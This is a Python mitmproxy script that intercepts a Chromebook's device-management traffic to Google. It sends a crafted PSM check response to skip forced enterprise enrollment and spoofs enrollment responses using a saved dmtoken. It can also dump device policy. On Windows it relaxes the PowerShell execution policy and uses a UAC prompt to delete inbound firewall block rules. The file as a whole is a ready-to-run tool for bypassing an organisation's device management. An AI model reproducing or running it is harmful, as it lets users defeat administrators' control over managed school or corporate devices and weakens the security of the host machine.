import argparse
import asyncio
import logging
import subprocess
import sys

from pathlib import Path

from mitmproxy import http, tls
from mitmproxy.options import Options
from mitmproxy.tools.dump import DumpMaster

from interfaces import device_management_backend_pb2 as dm
from interfaces import chrome_device_policy_pb2 as cdp

from google.protobuf.json_format import MessageToJson

parser = argparse.ArgumentParser()
parser.add_argument("-e", "--enroll", action="store_true", help="temporarily re enroll the device with the saved dmtoken")
parser.add_argument("-p", "--policy", action="store_true", help="dump device policy to policy.json")
parser.add_argument("-v", "--verbose", action="store_true", help="enable mitmproxy verbose logging")
parser.add_argument("-P", "--port", type=int, default=8080, help="port for the proxy server to listen on")
args = parser.parse_args()

class DMProxy:
    def __init__(self, master: DumpMaster, enroll: bool = False, policy: bool = False) -> None:
        self.master = master
        self.enroll = enroll
        self.policy = policy
        self.connected = False

        if enroll:
            dmtoken_file = Path("dmtoken.txt")

            if dmtoken_file.exists():
                self.deviceid, self.dmtoken = dmtoken_file.read_text().strip().split(":")
            else:
                self.deviceid = input("deviceid: ").strip()
                self.dmtoken = input("dmtoken: ").strip()

        if not enroll and not policy:
            self.psm_response = (Path(__file__).resolve().parent / "payload" / "psm_response.bin").read_bytes()

    def http_connect(self, flow: http.HTTPFlow) -> None:
        self.connected = True

    def request(self, flow: http.HTTPFlow) -> None:
        if self.policy:
            return
        if "/devicemanagement/" not in flow.request.path:
            return

        req_type = flow.request.query.get("request")

        if not self.enroll and req_type == "enterprise_psm_check":
            flow.response = http.Response.make(
                200, self.psm_response,
                {"Content-Type": "application/x-protobuffer"},
            )

            print("[proxy] sent crafted psm response to client")
            return

        if self.enroll and req_type == "device_state_retrieval":
            response = dm.DeviceManagementResponse()
            response.device_state_retrieval_response.restore_mode = 4

            flow.response = http.Response.make(
                200, response.SerializeToString(),
                {"Content-Type": "application/x-protobuffer"},
            )

            print("[proxy] spoofed device state retrieval response")
            return

        if self.enroll and req_type == "certificate_based_register":
            data = dm.DeviceManagementResponse()
            data.register_response.device_management_token = self.dmtoken
            data.register_response.enrollment_type = dm.DeviceRegisterResponse.ENTERPRISE

            flow.response = http.Response.make(
                200, data.SerializeToString(),
                {"Content-Type": "application/x-protobuffer"},
            )

            print("[proxy] spoofed device registration response with saved dmtoken")
            return

        if self.enroll:
            flow.request.query["deviceid"] = self.deviceid

    def tls_failed_client(self, data: tls.TlsData) -> None:
        print("[proxy] cert rejected: make sure ChromeOS is version 152 or below, or the cert may have been revoked. Powerwash and try again.")

    def response(self, flow: http.HTTPFlow) -> None:
        if not self.policy:
            return
        if "/devicemanagement/" not in flow.request.path:
            return
        if flow.response.status_code != 200:
            return

        if flow.request.query.get("request") == "policy":
            request = dm.DeviceManagementRequest()
            request.ParseFromString(flow.request.content)

            if request.policy_request.reason != dm.DevicePolicyRequest.BROWSER_START:
                return

            response = dm.DeviceManagementResponse()
            response.ParseFromString(flow.response.content)

            policy_data = dm.PolicyData()
            policy_data.ParseFromString(response.policy_response.responses[0].policy_data)

            settings = cdp.ChromeDeviceSettingsProto()
            settings.ParseFromString(policy_data.policy_value)

            policy_file = Path("policy.json")
            policy_file.write_text(MessageToJson(settings))

            print(f"[proxy] wrote device policy out to {policy_file.resolve()}")
            self.master.shutdown()

async def main():
    opts = Options(listen_port=args.port, allow_hosts=["m.google.com"])
    master = DumpMaster(opts, with_termlog=args.verbose, with_dumper=args.verbose)
    addon = DMProxy(master, enroll=args.enroll, policy=args.policy)
    master.addons.add(addon)

    if args.verbose:
        logging.getLogger().setLevel(logging.DEBUG)

    opts.update(emudhra=True)

    import socket
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
    except Exception:
        ip = "*"
    print(f"[proxy] make sure your Chromebook is connected to the same Wi-Fi network as this machine")
    print(f"[proxy] listening at {ip}:{args.port}")

    async def _watch():
        await asyncio.sleep(30)
        while not addon.connected:
            print("[proxy] no connections received yet. Make sure your Chromebook is pointed at this proxy with the right ip and port provided above.")
            await asyncio.sleep(15)

    asyncio.ensure_future(_watch())
    await master.run()

def fix_execution_policy() -> None:
    if sys.platform != "win32":
        return
    try:
        result = subprocess.run(
            ["powershell", "-Command", "Get-ExecutionPolicy -Scope CurrentUser"],
            capture_output=True, text=True
        )
        policy = result.stdout.strip()
        if policy in ("Restricted", "Undefined"):
            subprocess.run(
                [
                    "powershell",
                    "-Command",
                    "Set-ExecutionPolicy -ExecutionPolicy RemoteSigned -Scope CurrentUser -Force",
                ],
                check=True,
            )
            print("[proxy] set PowerShell execution policy to RemoteSigned for current user")
    except Exception as e:
        print(f"[proxy] warning: could not set execution policy: {e}")

def add_firewall_rule(port: int) -> None:
    if sys.platform != "win32":
        return
    try:
        block_check = subprocess.run(
            ["powershell", "-Command",
             f'Get-NetFirewallRule -Direction Inbound -Action Block | Get-NetFirewallPortFilter | Where-Object {{ $_.LocalPort -eq {port} }}'],
            capture_output=True, text=True
        )
        if block_check.stdout.strip():
            import ctypes
            remove_cmd = (
                f"Get-NetFirewallRule -Direction Inbound -Action Block | "
                f"Get-NetFirewallPortFilter | Where-Object {{ $_.LocalPort -eq {port} }} | "
                f"ForEach-Object {{ Remove-NetFirewallRule -Name $_.InstanceID }}"
            )
            ctypes.windll.shell32.ShellExecuteW(
                None, "runas", "powershell", f'-Command "{remove_cmd}"', None, 1
            )
            import time
            time.sleep(2)
            print(f"[proxy] removed inbound block rule(s) for port {port}")

        check = subprocess.run(
            ["powershell", "-Command",
             f'Get-NetFirewallRule -DisplayName "Allow Port {port}" -ErrorAction SilentlyContinue'],
            capture_output=True, text=True
        )
        if check.stdout.strip():
            print(f"[proxy] firewall rule for port {port} already exists")
            return

        import ctypes
        cmd = (
            f"New-NetFirewallRule -DisplayName 'Allow Port {port}' "
            f"-Direction Inbound -Protocol TCP -LocalPort {port} -Action Allow"
        )
        info = ctypes.windll.shell32.ShellExecuteW(
            None, "runas", "powershell", f'-Command "{cmd}"', None, 1
        )
        if info <= 32:
            print(f"[proxy] warning: UAC prompt was dismissed or failed (firewall rule not created)")
        else:
            import time
            time.sleep(2)
            verify = subprocess.run(
                ["powershell", "-Command",
                 f'Get-NetFirewallRule -DisplayName "Allow Port {port}" -ErrorAction SilentlyContinue'],
                capture_output=True, text=True
            )
            if verify.stdout.strip():
                print(f"[proxy] firewall rule for port {port} created")
            else:
                print(f"[proxy] warning: firewall rule may not have been created")
    except Exception as e:
        print(f"[proxy] warning: could not create firewall rule: {e}")

try:
    fix_execution_policy()
    add_firewall_rule(args.port)
    asyncio.run(main())
except KeyboardInterrupt:
    pass
